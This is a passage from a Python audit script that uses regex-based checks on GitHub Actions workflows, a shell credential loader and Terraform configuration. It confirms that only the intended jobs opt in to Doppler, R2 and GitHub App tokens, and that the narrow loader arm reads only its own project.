                     if not l.lstrip().startswith("#"))
    cm = re.search(r'case\s+"?\$(?:\{DP_PROJECT[^"}]*\}|PROJECT)"?\s+in\b(.*?)\besac\b', _ldc, re.S)
    if cm is None:
        g7i_bad.append("[allow-list] no `case` dispatch on the project variable found")
    else:
        alts = set()
        for am in re.finditer(r'([A-Za-z0-9_-]+(?:\|[A-Za-z0-9_-]+)*)\)\s*;;', cm.group(1)):
            alts |= set(am.group(1).split("|"))
        if alts != {"soleur-infra-privileged", "soleur-deploy-channel"}:
            g7i_bad.append("[allow-list] project alternatives are %s, not exactly the two" % sorted(alts))
        sm = re.search(r'(^|\n)\s*\*\s*\)(.*?);;', cm.group(1), re.S)
        if sm is None or "exit 1" not in sm.group(2):
            g7i_bad.append("[allow-list] no `*` arm exiting non-zero")
    ls = _ldc.split("\n")
    # The arm is a BLOCK: its `if` line ends in `then`. A one-line `if …; then …; fi` that merely names the
    # project in a compound test (#13623-B's pre-split `r2_tok` refusal) is not the arm, and taking it as the
    # arm start lost the `fi` count. Fail-closed direction: an arm written on one line reds arm-missing.
    si = next((i for i, l in enumerate(ls)
               if re.match(r"\s*if\b", l) and "PROJECT" in l and '"soleur-deploy-channel"' in l
               and re.search(r"\bthen\s*$", l)), None)
    g7i_arm = ""
    if si is None:
        g7i_bad.append("[arm-missing] no arm selecting soleur-deploy-channel")
    else:
        depth, ei = 0, None
        for i in range(si, len(ls)):
            s = ls[i].lstrip()
            # A one-line `if …; then …; fi` opens and closes on its own line (#13626's in-arm opt-in refusal):
            # net zero, so it can neither end the arm early nor leave it unclosed.
            if re.match(r"if\b", s) and not re.search(r"[;\s]fi\s*;?\s*$", s):
                depth += 1
            elif re.match(r"fi\b", s):
                depth -= 1
                if depth == 0:
                    ei = i
                    break
        if ei is None:
            g7i_bad.append("[arm-missing] the narrow arm's `fi` was not found")
        else:
            g7i_arm = "\n".join(ls[si:ei + 1])
    if g7i_arm:
        di = g7i_arm.find("doppler secrets download")
        if di < 0:
            g7i_bad.append("[no-download] the narrow arm makes no `doppler secrets download`")
            pre = g7i_arm
        else:
            pre = g7i_arm[:di]
        if not (re.search(r'-z\s+"?\$\{DP_DEPLOY_CHANNEL:-\}"?', pre)
                and "no_credential_source" in pre and "exit 1" in pre):
            g7i_bad.append("[empty-token] no `-z DP_DEPLOY_CHANNEL` no_credential_source refusal before the first doppler call")
        if "prd_terraform" in g7i_arm:
            g7i_bad.append("[no-prd_terraform] the arm names prd_terraform")
        if not (re.search(r"-p\s+soleur-deploy-channel\b", g7i_arm) and re.search(r"-c\s+prd\b", g7i_arm)):
            g7i_bad.append("[read-shape] the arm does not read soleur-deploy-channel/prd explicitly")
        for _line, _m in cmd_sites(g7i_arm, G7I_DOPPLER):
            if not (re.search(r"-p\s+soleur-deploy-channel\b", _line)
                    and re.search(r"-c\s+prd\b", _line)):
                g7i_bad.append("[argv-totality] a doppler invocation inside the arm lacks "
                               "`-p soleur-deploy-channel -c prd`: %s" % _line.strip()[:80])
        if not re.search(r'emit\s+source\s+"?tier_b_deploy_channel', g7i_arm):
            g7i_bad.append("[arm-totality] the arm lost its terminal `emit source "
                           "\"tier_b_deploy_channel\"` -- a line-initial `fi` inside a string "
                           "or heredoc truncated it, or the emit itself was dropped")
check("G7i: the loader's narrow arm admits exactly {soleur-infra-privileged, soleur-deploy-channel} "
      "before any Doppler call, refuses an empty deploy-channel token with the named "
      "no_credential_source verdict first, points EVERY `doppler` invocation inside the arm "
      "(any subcommand, verb-less forms included) at soleur-deploy-channel/prd, and never "
      "reads prd_terraform (behavioural proof: infra-credentials.test.sh dc1-dc9)",
      not g7i_bad, "clauses=%s" % sorted({b[1:b.index("]")] for b in g7i_bad}))

# G6l -- the provider fact the state-residency argument rests on.
g6_lock = os.path.join(REPO, G6_LOCK_REL)
g6_ver = ""
if os.path.isfile(g6_lock):
    lm = re.search(r'provider\s+"registry\.terraform\.io/hetznercloud/hcloud"\s*\{\s*version\s*=\s*"([^"]+)"',
                   open(g6_lock, encoding="utf-8", errors="replace").read())
    g6_ver = lm.group(1) if lm else ""
check("G6l: the locked hcloud provider is %s, the version measured to store user_data as a hash "
      "(the token rides in web user_data) [locked: %s]" % (G6_HCLOUD_PIN, g6_ver or "<unreadable>"),
      g6_ver == G6_HCLOUD_PIN, "lock=%s" % g6_ver)

# G6o -- every plan context computes the same plan: no plan-visible attribute depends on an input
# that differs between the opted-in jobs and every other one (the token, which is "" outside the
# three opt-in jobs, and the delivering-job flag). Otherwise the Tier-A PR plan, the drift job and
# the push apply plan a change the opted-in apply undoes -- after R3, a deploy_pipeline_fix replace
# on every drift run (user-impact P1). A context-varying input may appear only in a lifecycle block
# (a precondition), a provisioner (not in the plan), or an attribute the resource ignore_changes.
# Unlike G6c's state taint, NOTHING is admitted here: a boolean about the token varies too.
G6_CTX_SEEDS = {G6_VAR, "var.github_app_runtime_token_delivered"}
MODULE_OPEN = re.compile(r'^module\s+"([A-Za-z0-9_-]+)"\s*\{', re.M)
g6_ctx = set(G6_CTX_SEEDS)
while True:
    grown = {"local." + n for n, e in g6_locals if "local." + n not in g6_ctx and g6_refs_any(e, g6_ctx)}
    if not grown:
        break
    g6_ctx |= grown
g6_bad_o, g6_n_ign = [], 0
for rel, t in g6_tf:
    blocks = [("resource", m, b) for m, b in block_bodies(t, RES_OPEN)] + \
             [("data", m, b) for m, b in block_bodies(t, DATA_OPEN)] + \
             [("module", m, b) for m, b in block_bodies(t, MODULE_OPEN)]
    for kind, m, b in blocks:
        addr = "%s.%s" % (m.group(1), m.group(2)) if kind != "module" else "module.%s" % m.group(1)
        ign = set()
        if kind == "resource":
            for im in re.finditer(r"\bignore_changes\s*=\s*\[([^\]]*)\]", b):
                ign |= {x.strip() for x in im.group(1).split(",") if x.strip()}
        for an, ae in g6_attrs(b):
            if not g6_refs_any(ae, g6_ctx):
                continue
            if an in ign:
                g6_n_ign += 1
                continue
            g6_bad_o.append("%s %s %s.%s" % (rel, kind, addr, an))
check("G6o: no plan-visible attribute (resource, data or module) depends on the token or the delivering-job "
      "flag, so every plan context (Tier-A PR plan, drift job, push apply, opted-in apply) computes the same "
      "deploy_pipeline_fix trigger [%d context-varying names, %d ignore_changes-exempt uses]" % (len(g6_ctx), g6_n_ign),
      len(g6_tf) >= 1 and not g6_bad_o, sorted(set(g6_bad_o))[:5])

# G6q -- the EXACT set of jobs that opt in to the token. G6a's population check is `>= 1`, so a
# dropped opt-in (web-1 would render the line empty forever) or a fourth one stayed green.
G6_OPTIN_EXPECTED = ({"workflows/apply-deploy-pipeline-fix.yml::apply",
                      "workflows/apply-web-platform-infra.yml::web_host_create",
                      "workflows/apply-web-platform-infra.yml::web_host_replace"}
                     if CHECK_GIT else {"workflows/tierb-apply.yml::apply"})
# ONE loader identity for G6q, G8a and G8b (#13199 P3 review): any `uses:` whose `.github`-relative
# target is the loader, however it is spelled -- local, `..`-spelled, or a remote
# owner/repo/.github/...@ref pin (g7f_target normalises all three). G8b then requires the one
# canonical spelling, so a variant is counted here AND refused there.
G8_LOADER_TARGET, G8_LOADER_CANON = "actions/infra-credentials", "./.github/actions/infra-credentials"
G8_OPTIN_KEYS = ("r2-account-tokens", "github-app-runtime-token", "doppler-token-tf", "doppler-token-r2-account-tokens",
                 "inngest-flip-read-token")
def is_loader(uses):
    return g7f_target(uses) == G8_LOADER_TARGET

def raw_steps(j):
    jobs_ = raw_doc(j.rel, j.wtext).get("jobs")
    body = jobs_.get(j.name) if isinstance(jobs_, dict) else None
    st_ = body.get("steps") if isinstance(body, dict) else None
    return [x for x in (st_ or []) if isinstance(x, dict)]

# The OPT-IN WALKER, shared by G6q and G8a (#13199 P3, S2). A loader step counts as opted in to
# <key> whenever the key is PRESENT and its RAW value is anything other than the literal `false`: a
# literal-`true`-only count is blind to an `${{ ... }}` expression that evaluates to "true" at run
# time. Values are compared by EXACT string (no strip, no bool coercion) against an expected
# (job -> value) map, so an expression where `true` belongs, a `yes`, or a `' true'` reds as well.
# INPUT NAMES ARE CASE-INSENSITIVE (#12158 review SE-1): the Actions runner builds step inputs in an
# OrdinalIgnoreCase dictionary and `${{ inputs.X }}` resolves case-insensitively, so `Inngest-Flip-Read-Token: true`
# opts a job in exactly as `inngest-flip-read-token: true` does. with_ci() is the ONE case-folded `with:`/`inputs:`
# key VALUE reader for every loader-input row (G1j legacy fallback, G6q, G8a, G8c, G8k via loader_optins, and G8b's
# opt-in-to-a-non-loader check). ci_key() and with_ci() are defined above G1j, which runs first, with the SEC-9
# note on why the fold is .upper(). G8b refuses any loader `with:` key that is not byte-equal to an input the loader
# declares, with no fold at all, so a spelling this fold misses (U+212A) is still refused. Two case variants on one step
# (`x: false` + `X: true`) collapse to their joined values, which is never a mapped value, so they red.
def loader_optins(key):
    got = {}
    for j in jobs:
        for st in raw_steps(j):
            if not is_loader(st.get("uses")):
                continue
            vals = ["" if x is None else str(x) for x in with_ci(st.get("with"), key)]
            if not vals or all(v == "false" for v in vals):
                continue
            got[j.id] = vals[0] if len(vals) == 1 else "|".join(vals)
    return got

def optin_diff(got, want):
    return "missing=%s extra=%s wrong-value=%s" % (
        sorted(set(want) - set(got)), sorted(set(got) - set(want)),
        sorted("%s=%s" % (k, got[k]) for k in got if k in want and got[k] != want[k]))

G6_OPTIN_MAP = {k: "true" for k in G6_OPTIN_EXPECTED}
g6_optin = loader_optins("github-app-runtime-token")
check("G6q: exactly the delivering jobs opt in to the token (github-app-runtime-token: true; any value but the "
      "literal false counts) [%d opted in, %d expected]" % (len(g6_optin), len(G6_OPTIN_EXPECTED)),
      g6_optin == G6_OPTIN_MAP, optin_diff(g6_optin, G6_OPTIN_MAP))

# G8a (#13199 P3) -- the EXACT set of jobs that opt in to the two account-wide R2 tokens, with the
# exact value each carries. The drift job opts in only on its web-root leg, by exactly this
# expression; its matrix must still list that leg, or a renamed directory leaves an opt-in that
# never fires (and the web leg's R2 refresh 401s). To add a job: the `with:` line on its loader
# step AND this map, in the same PR (runbook infra-credential-tiers-8209.md, "R2 account tokens").
R2_DRIFT_EXPR = "${{ matrix.directory == 'apps/web-platform/infra' }}"
R2_OPTIN_EXPECTED = ({"workflows/apply-web-platform-infra.yml::apply": "true",
                      "workflows/apply-deploy-pipeline-fix.yml::apply": "true",
                      "workflows/scheduled-terraform-drift.yml::drift-check": R2_DRIFT_EXPR}
                     if CHECK_GIT else
                     {"workflows/tierb-apply.yml::apply": "true",
                      "workflows/tierb-drift.yml::drift-check": R2_DRIFT_EXPR})
r2_optin = loader_optins("r2-account-tokens")
g8a_bad = []
for jid, v in sorted(r2_optin.items()):
    if v != R2_DRIFT_EXPR:
        continue
    jb = next((j for j in jobs if j.id == jid), None)
    strat = jb.body.get("strategy") if jb else None
    mat = strat.get("matrix") if isinstance(strat, dict) else None
    dirs = mat.get("directory") if isinstance(mat, dict) else None
    flat = [str(d) for d in dirs] if isinstance(dirs, list) else []
    if "apps/web-platform/infra" not in flat:
        g8a_bad.append("%s: matrix.directory does not list apps/web-platform/infra" % jid)
check("G8a: exactly the R2-managing jobs opt in to r2-account-tokens, each with its exact value, and the drift "
      "job's matrix still lists the web root [%d opted in, %d expected]" % (len(r2_optin), len(R2_OPTIN_EXPECTED)),
      r2_optin == R2_OPTIN_EXPECTED and not g8a_bad,
      "%s %s" % (optin_diff(r2_optin, R2_OPTIN_EXPECTED), g8a_bad))

# ── G8c / G8d / G8e / G8g (#13626, #13623-B) ──────────────────────────────────────
# DOPPLER_TOKEN_TF is WITHHELD by the loader unless a job opts in with `doppler-token-tf` (#13626). A
# withhold is a fail-closed gate, so it needs a REVERSE census as well as an exact map: G8c pins the
# reviewed map, G8d derives the needs set from the tree and asserts the two are equal, so neither can
# move alone (learning 2026-12-01-a-fail-closed-gate-must-census-the-callers-that-can-never-satisfy-it).
# The stand-in literal is READ from the loader's `readonly DTF_STANDIN='...'` line, never copied here (pattern
# P2): a census-own copy let the loader's literal change while every reader still refused the old one. G8g reds
# unless exactly one such line exists.
_dtf_loader = docs.get(LOADER_REL)
DTF_STANDIN_LINES = re.findall(r"readonly DTF_STANDIN='([^']+)'", _dtf_loader[1]) if _dtf_loader else []
DTF_STANDIN = DTF_STANDIN_LINES[0] if len(DTF_STANDIN_LINES) == 1 else None
DTF_NAME_RE = re.compile(r"(?<![A-Za-z0-9_])(?:DOPPLER_TOKEN_TF|TF_VAR_doppler_token_tf)(?![A-Za-z0-9_])")
# The ONE read predicate, shared by G8d's shell scan and G8g (structural F2, quality F8). A READ is a `$NAME` /
# `${NAME` expansion or a `${{ env.NAME }}` expression; a bare name (a message string, an allow-list, a
# --preserve-env list) is NOT one, so a refusal sentence naming the token cannot mark every caller of the script
# that prints it as needing the token. `${!NAME*}` (a NAME listing) is not a read either. G8d's step `env:`/`if:`
# limb keeps DTF_NAME_RE: there a bare name is an expression operand. RESIDUAL: an indirect read (`printenv
# NAME`, `${!var}` with var=NAME) is not seen.
_DTF_NAMES = r"(?:DOPPLER_TOKEN_TF|TF_VAR_doppler_token_tf)"
DTF_READ_RE = re.compile(r"\$\{?%s(?![A-Za-z0-9_])|\$\{\{\s*env\.%s\s*\}\}" % (_DTF_NAMES, _DTF_NAMES))
DTF_PROVIDER = re.compile(r"\bdoppler_token\s*=\s*var\.doppler_token_tf\b")
# D4: a job NEEDS the token iff it runs one of these on a doppler-provider root (whatever its -target
# list: every root variable resolves before -target pruning), or a run step / invoked or sourced script
# reads either name. `output`, `state`, `init`, `validate`, `fmt` and `show` read no provider config.
# `console` was measured on Terraform 1.17.2 (2026-12-08, scratch root with `provider "doppler" {
# doppler_token = var.doppler_token_tf }` and the variable unset): rc=0, the provider is not configured,
# so it is not-needs.
DTF_NEEDS_VERBS = {"plan", "apply", "destroy", "import", "refresh"}
DTF_DREAD = re.compile(r"doppler-read\.sh[\"']?\s+(tf|tfapply)\b")
DTF_CD = re.compile(r"(?:^|[;&|({]|\bthen\b|\bdo\b|\belse\b)\s*(?:cd|pushd)\s+([^\s;&|)]+)")
DTF_SRC = re.compile(r"(?:^|[;&|({]|\bthen\b|\bdo\b|\belse\b)\s*(?:source|\.)\s+([^\s;&|)]*(?:/|\.sh)[^\s;&|)]*)")
DTF_SH_TOKEN = re.compile(r"[^\s\"'`;|&()<>=,]+\.sh(?![\w.-])")
DTF_ASSIGN = re.compile(r"^\s*(?:export\s+|readonly\s+|local\s+|declare\s+(?:-[a-zA-Z]+\s+)?)?([A-Za-z_][A-Za-z0-9_]*)=(\"[^\"`]*\"|'[^']*'|[^\s\"'`;|&()]*)\s*(?:#.*)?$")
DTF_UNRES = "\x00"
DTF_WS = "\x01"

dtf_roots = sorted(r for r in tf_roots() if any(DTF_PROVIDER.search(read_tf(p)) for p in tf_files(r)))

def dtf_dequote(line):
    """Unquote every quoted WORD that holds no whitespace (`"$GITHUB_WORKSPACE/scripts/x.sh"`, `-chdir="$D"`),
    so a quoted path or flag is read as code while a quoted sentence (operator prose) stays data for in_code.
    A script's own directory (`$(dirname "$0")`, `$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)`) is first
    folded to the one-word `$__DIR__`, which the script-relative resolution strips."""
    line = re.sub(r"\$\(\s*dirname\s+[^()]*\)", "$__DIR__", line)
    line = re.sub(r"\$\(\s*cd\s+\"?\$__DIR__\"?\s*&&\s*pwd\s*\)", "$__DIR__", line)
    line = re.sub(r'"([^"\s]*)"', r"\1", line)
    return re.sub(r"'([^'\s]*)'", r"\1", line)

def dtf_expand(s, envmap, leg):
    """`s` with every expression and shell variable expanded from the job/step env, the leg's matrix values and
    the run body's literal assignments. The workspace becomes DTF_WS; anything unknown becomes DTF_UNRES."""
    s = str(s)
    for _ in range(4):
        s0 = s
        s = re.sub(r"\$\{\{\s*matrix\.([A-Za-z0-9_-]+)\s*\}\}", lambda m: str(leg.get(m.group(1), DTF_UNRES)), s)
        s = re.sub(r"\$\{\{\s*github\.workspace\s*\}\}", DTF_WS, s)
        s = re.sub(r"\$\{\{\s*env\.([A-Za-z_][A-Za-z0-9_]*)\s*\}\}", lambda m: envmap.get(m.group(1), DTF_UNRES), s)
        s = re.sub(r"\$\{\{[^}]*\}\}", DTF_UNRES, s)
        s = re.sub(r"\$\{GITHUB_WORKSPACE(?::-[^}]*)?\}|\$GITHUB_WORKSPACE\b", DTF_WS, s)
        s = re.sub(r"\$\{([A-Za-z_][A-Za-z0-9_]*):-([^}$]*)\}", lambda m: envmap.get(m.group(1), m.group(2)), s)
        s = re.sub(r"\$\{([A-Za-z_][A-Za-z0-9_]*)\}|\$([A-Za-z_][A-Za-z0-9_]*)",
                   lambda m: envmap.get(m.group(1) or m.group(2), DTF_UNRES), s)
        if s == s0:
            break
    return s

def dtf_path(raw, cwd, envmap, leg):
    """A repo-relative directory/file for `raw` seen from `cwd`, '/abs' for a path outside the repo, or None."""
    if cwd is None:
        return None
    p = dtf_expand(raw.strip("\"'"), envmap, leg)
    if DTF_UNRES in p or "$" in p:
        return None
    if p.startswith(DTF_WS):
        p = p[len(DTF_WS):].lstrip("/")
    elif p.startswith("/"):
        return "/" + posixpath.normpath(p).lstrip("/")
    else:
        p = posixpath.join(cwd, p)
    p = posixpath.normpath(p) if p else "."
    return "" if p == "." else p

DTF_PASSTHROUGH = "scripts/lib/doppler-read.sh"  # its `terraform "$@"` is modelled at the caller by DTF_DREAD

def dtf_scan(text, cwd, envmap, leg, src, depth, origin, acc, seen):
    """Walk one shell text: record needs reasons and unclassified sites in `acc`. `src` is None for a run body,
    else the repo path of the script being read. A run body's invoked scripts are read (depth 1), and the
    files those scripts source (depth 2), one level each by contract."""
    envmap = dict(envmap)
    for raw in sh_code_lines(text):
        am = DTF_ASSIGN.match(raw)
        if am:
            v = am.group(2)
            envmap[am.group(1)] = v[1:-1] if v[:1] == "'" else dtf_expand(v.strip('"'), envmap, leg)
        line = dtf_dequote(raw)
        if DTF_READ_RE.search(line):
            acc["needs"].append("%s reads the token" % origin)
        for m in DTF_CD.finditer(line):
            if in_code(line, m.start(1)):
                cwd = dtf_path(m.group(1), cwd, envmap, leg)
        printing = PRINTS.match(line.lstrip()) is not None
        for m in SH_TF.finditer(line):
            if (printing and in_quotes(line, m.start())) or not in_code(line, m.start()):
                continue
            words = re.split(r"[;|&)]", line[m.end():], maxsplit=1)[0].split()
            chdir, verb = None, None
            for w in words:
                if w.startswith("-chdir="):
                    chdir = w[len("-chdir="):]
                elif w.startswith("-"):
                    continue
                else:
                    verb = w
                    break
            if verb is None or not re.match(r"^[a-z][a-z-]*$", verb):
                if verb is not None and "$" in verb and src != DTF_PASSTHROUGH:
                    acc["unclassified"].append("%s: terraform %s (verb not literal)" % (origin, verb[:30]))
                continue
            if verb not in DTF_NEEDS_VERBS:
                continue
            d = dtf_path(chdir, cwd, envmap, leg) if chdir is not None else cwd
            if d is None:
                acc["unclassified"].append("%s: terraform %s in an unresolvable directory" % (origin, verb))
            elif d in dtf_roots:
                acc["needs"].append("%s: terraform %s on %s" % (origin, verb, d))
        for m in DTF_DREAD.finditer(line):
            if in_code(line, m.start()):
                nxt = (line[m.end():].split() or [""])[0]
                if nxt in DTF_NEEDS_VERBS or "$" in nxt:
                    acc["needs"].append("%s: doppler-read.sh %s %s (apps/web-platform/infra)" % (origin, m.group(1), nxt))
        if depth >= 2:
            continue
        refs = [m.group(0) for m in DTF_SH_TOKEN.finditer(line) if in_code(line, m.start())] if depth == 0 else []
        refs += [m.group(1) for m in DTF_SRC.finditer(line) if in_code(line, m.start(1))]
        for ref in dict.fromkeys(refs):
            if any(c in ref for c in "*?[") or "://" in ref:
                continue
            if re.search(r"\$\{?(RUNNER_TEMP|TMPDIR|TMP)\b", ref):
                continue  # a runner-local script written by a heredoc in this same body, which was read above
            cands = [dtf_path(ref, cwd, envmap, leg), dtf_path(ref, "", envmap, leg)]
            if depth == 1:
                # a script's own `source "$(dirname "$0")/lib/x.sh"` / `"$SCRIPT_DIR/x.sh"` is script-relative
                rel = re.sub(r"^(?:\$\((?:[^()]|\([^()]*\))*\)|\$\{?[A-Za-z_][A-Za-z0-9_]*\}?)/", "", ref.strip("\"'"))
                cands += [posixpath.normpath(posixpath.join(posixpath.dirname(src), rel)), posixpath.normpath(rel)]
            hits = [c for c in cands if c and not c.startswith("/") and "$" not in c
                    and os.path.isfile(os.path.join(REPO, c))]
            if not hits:
                if depth == 0:
                    acc["unclassified"].append("%s: invoked script %s does not resolve to a repo file" % (origin, ref[:60]))
                else:
                    acc["unclassified"].append("%s: sourced file %s does not resolve to a repo file" % (origin, ref[:60]))
                continue
            sp = hits[0]
            if (sp, depth, cwd) in seen:
                continue
            seen.add((sp, depth, cwd))
            stext = open(os.path.join(REPO, sp), encoding="utf-8", errors="replace").read()
            dtf_scan(stext, cwd, envmap, leg, sp, depth + 1, "%s via %s" % (origin, sp), acc, seen)

def dtf_legs(j):
    """One dict per matrix leg (the cartesian product of the list-valued keys); [{}] for a plain job."""
    strat = j.body.get("strategy")
    mat = strat.get("matrix") if isinstance(strat, dict) else None
    if not isinstance(mat, dict):
        return [{}]
    keys = [k for k, v in mat.items() if isinstance(v, list) and k not in ("include", "exclude")]
    legs = [{}]
    for k in keys:
        legs = [dict(l, **{k: str(v)}) for l in legs for v in mat[k]]
    return legs

def dtf_composite(uses):
    """(rel, doc) of the LOCAL composite action a `uses:` names, or None. The loader is excluded: it is the
    token's producer (it names DOPPLER_TOKEN_TF to export or withhold it), not a consumer."""
    t = g7f_target(uses)
    if t is None or not str(uses).strip().startswith("./") or t == G8_LOADER_TARGET:
        return None
    for rel in (t + "/action.yml", t + "/action.yaml"):
        if rel in docs:
            return rel, docs[rel][0]
    return None

# Composite nesting bound. It exists for TERMINATION (a composite that uses itself, directly or through another,
# would recurse forever: `seen` is keyed on scripts, not composites). 3 = headroom over the measured tree: on
# 2026-12-09 no local composite uses another (a workflow step calling a composite is the deepest chain). A composite
# one past the bound is not skipped: its job is UNCLASSIFIED and G8d reds, so the bound can never hide a need.
DTF_COMPOSITE_DEPTH = 3

def dtf_steps(steps, jenv, jwd, leg, origin, acc, seen, depth=0):
    """Scan a step list: a run body as dtf_scan does, and a LOCAL composite action's `runs.steps[].run` the
    same way (TD-F4 / arch P3), its `${{ inputs.X }}` bound from the caller's `with:` (else the input's default)
    and `${{ github.action_path }}` to the action directory. A nested composite's own `with:` is bound the same
    way, so an input passed through two levels resolves. Nested composites are followed to DTF_COMPOSITE_DEPTH;
    one past it is UNCLASSIFIED (reds), never skipped."""
    for i, s in enumerate(steps):
        if not isinstance(s, dict):
            continue
        envmap = dict(jenv)
        envmap.update({k: str(v) for k, v in (s.get("env") or {}).items()})
        envmap = {k: dtf_expand(v, jenv, leg) for k, v in envmap.items()}
        extra = jdump({k: s.get(k) for k in ("env", "if") if k in s})
        if DTF_NAME_RE.search(extra):
            acc["needs"].append("%s %d env/if names the token" % (origin, i))
        if s.get("uses"):
            comp = dtf_composite(s.get("uses"))
            if comp is None:
                continue
            crel, cdoc = comp
            if depth >= DTF_COMPOSITE_DEPTH:
                acc["unclassified"].append("%s %d: composite %s nested deeper than %d (not followed)"
                                           % (origin, i, crel, DTF_COMPOSITE_DEPTH))
                continue
            ins = {k: "" if (v or {}).get("default") is None else str(v["default"])
                   for k, v in (cdoc.get("inputs") or {}).items() if isinstance(v, dict) or v is None}
            ins.update({k: str(v) for k, v in (s.get("with") or {}).items()})
            ins = {k: dtf_expand(v, envmap, leg) for k, v in ins.items()}
            apath = DTF_WS + "/.github/" + posixpath.dirname(crel)
            def bind(v, ins=ins, apath=apath):
                v = re.sub(r"\$\{\{\s*inputs\.([A-Za-z0-9_-]+)\s*\}\}", lambda m: ins.get(m.group(1), DTF_UNRES), str(v))
                return re.sub(r"\$\{\{\s*github\.action_path\s*\}\}|\$\{?GITHUB_ACTION_PATH\}?", apath, v)
            runs_ = cdoc.get("runs")
            csteps = [dict(cs, **{k: bind(cs[k]) for k in ("run", "working-directory") if k in cs},
                           env={k: bind(v) for k, v in (cs.get("env") or {}).items()},
                           **({"with": {k: bind(v) for k, v in cs["with"].items()}}
                              if isinstance(cs.get("with"), dict) else {}))
                      for cs in ((runs_.get("steps") or []) if isinstance(runs_, dict) else []) if isinstance(cs, dict)]
            # a composite step's directory is the workspace root, not the caller's defaults.run
            dtf_steps(csteps, envmap, "", leg, "%s %d via %s" % (origin, i, crel), acc, seen, depth + 1)
            continue
        wd = s.get("working-directory") or jwd
        cwd = dtf_path(str(wd), "", envmap, leg) if wd else ""
        dtf_scan(str(s.get("run") or ""), cwd, envmap, leg, None, 0, "%s %d" % (origin, i), acc, seen)

def dtf_job(j):
    """(needed legs, all legs, unclassified) for one job."""
    legs = dtf_legs(j)
    needed, uncl, why = [], [], {}
    jwd = ((j.body.get("defaults") or {}).get("run") or {}).get("working-directory") or ""
    for leg in legs:
        acc = {"needs": [], "unclassified": []}
        seen = set()
        dtf_steps(j.steps, j.env, jwd, leg, "step", acc, seen)
        if acc["needs"]:
            needed.append(leg)
            why[jdump(leg)] = acc["needs"][:2]
        uncl += acc["unclassified"]
    return needed, legs, sorted(set(uncl)), why

def dtf_value(needed, legs):
    """The exact opt-in value the derivation demands: "true" when every leg needs the token, else the expression
    selecting exactly the needed legs (the drift job's web-leg form), else None."""
    if not needed:
        return None
    if len(needed) == len(legs):
        return "true"
    conds = []
    for leg in needed:
        conds.append(" && ".join("matrix.%s == '%s'" % (k, v) for k, v in sorted(leg.items())))
    return "${{ %s }}" % " || ".join(conds)

def is_broad_loader(st):
    """A loader step on the broad (Tier-B / legacy) arm: the deploy-channel arm never exports the token."""
    if not is_loader(st.get("uses")):
        return False
    w = st.get("with")
    # Exact-case on purpose (#12158 review SE-1): a case-variant `Doppler-Project:` is read as broad, which only
    # WIDENS the G8d population. Folding it here would move a step out of the check, so this reader stays exact.
    return not (isinstance(w, dict) and str(w.get("doppler-project", "")) == "soleur-deploy-channel")

dtf_pop = [j for j in jobs if any(is_broad_loader(st) for st in raw_steps(j))]
dtf_derived, dtf_uncl, dtf_why = {}, [], {}
for j in dtf_pop:
    _needed, _legs, _uncl, _why = dtf_job(j)
    _v = dtf_value(_needed, _legs)
    if _v is not None:
        dtf_derived[j.id] = _v
        dtf_why[j.id] = next(iter(_why.values()))[0]
    dtf_uncl += ["%s: %s" % (j.id, u) for u in _uncl]

# G8c (#13626) -- the EXACT doppler-token-tf map, values included (the reviewed literal G8d checks the tree
# against). The drift job opts in on its web-root leg only, by the R2 expression. To add a job: its loader
# step's `doppler-token-tf: true` AND this map, in the same PR (runbook infra-credential-tiers-8209.md).
DTF_OPTIN_EXPECTED = ({"workflows/%s::%s" % (f, jn): "true" for f, jns in (
                          ("apply-deploy-pipeline-fix.yml", ("apply",)),
                          ("apply-web-platform-infra.yml", (
                              "apply", "inngest_host", "inngest_host_replace", "registry_host_replace",
                              "registry_region_migrate", "registry_luks_recut", "git_data_host_replace",
                              "workspaces_luks_cutover", "web_host_create", "web_host_replace",
                              "git_data_host_create", "inngest_link_flag", "vector_redeliver")),
                          ("workspaces-luks-recut.yml", ("workspaces_luks_recut",)),
                          ("bastion-host-create.yml", ("bastion_host_create",)),
                          ("bastion-host-replace.yml", ("bastion_host_replace",)),
                          ("cf-lb-overlay.yml", ("ga_overlay", "ga_monitor_fix", "ga_monitor_https", "ga_pool_update")),
                          ("apply-git-data-root-key.yml", ("apply",)),
                          ("git-data-rung2-rehearsal.yml", ("rehearse", "teardown")),
                          ("inngest-provision-rehearsal.yml", ("rehearse", "teardown")),
                          ("inngest-key-rotate.yml", ("apply1", "reboot", "apply2")),
                          ("key-rotate.yml", ("apply", "clear")),
                          ("mint-origin-ca-cert.yml", ("mint",)),
                          ("web-host-escrow-diagnose.yml", ("escrow-check",)),
                          ("web1-mgmt-failover.yml", ("actuate",)))
                       for jn in jns}
                      if CHECK_GIT else {"workflows/tierb-apply.yml::apply": "true"})
DTF_OPTIN_EXPECTED["workflows/%s::drift-check" % ("scheduled-terraform-drift.yml" if CHECK_GIT else "tierb-drift.yml")] = R2_DRIFT_EXPR
dtf_optin = loader_optins("doppler-token-tf")
g8c_bad = []
for jid, v in sorted(dtf_optin.items()):
    if v != R2_DRIFT_EXPR:
        continue
    jb = next((j for j in jobs if j.id == jid), None)
    if jb is None or {"directory": "apps/web-platform/infra"} not in dtf_legs(jb):
        g8c_bad.append("%s: matrix.directory does not list apps/web-platform/infra" % jid)
check("G8c: exactly the jobs that need DOPPLER_TOKEN_TF opt in to doppler-token-tf, each with its exact value, and "
      "the drift job's matrix still lists the web root [%d opted in, %d expected]" % (len(dtf_optin), len(DTF_OPTIN_EXPECTED)),
      dtf_optin == DTF_OPTIN_EXPECTED and not g8c_bad,
      "%s %s" % (optin_diff(dtf_optin, DTF_OPTIN_EXPECTED), g8c_bad))

# G8d (#13626) -- the REVERSE census: the needs set DERIVED from the tree equals both the G8c map and the
# opt-ins actually written, so a job that needs the token and does not opt in (it would plan with the inert
# stand-in and die on a 401), or a job that opts in without needing it (needless reach), reds. Derivation
# (D4): every broad-arm loader job; a terraform plan/apply/destroy/import/refresh whose directory (resolved from
# working-directory, `cd`, `-chdir=`, job/workflow `env:` and the matrix leg) is a root whose provider takes
# `doppler_token = var.doppler_token_tf` (roots discovered from *.tf, never listed), or a `doppler-read.sh
# tf|tfapply` call (it pins apps/web-platform/infra), or a read of either token name -- in a run body, in a
# LOCAL composite action's `runs.steps[].run` (read like a run body, nested composites to DTF_COMPOSITE_DEPTH), in a repo
# script either of those invokes, or in a file that script sources (one level each). An unresolvable terraform
# directory, a non-literal terraform verb, an unresolvable invoked/sourced script, or a composite nested deeper than
# DTF_COMPOSITE_DEPTH is UNCLASSIFIED and reds. A READ is DTF_READ_RE (an expansion, never a bare name in a message).
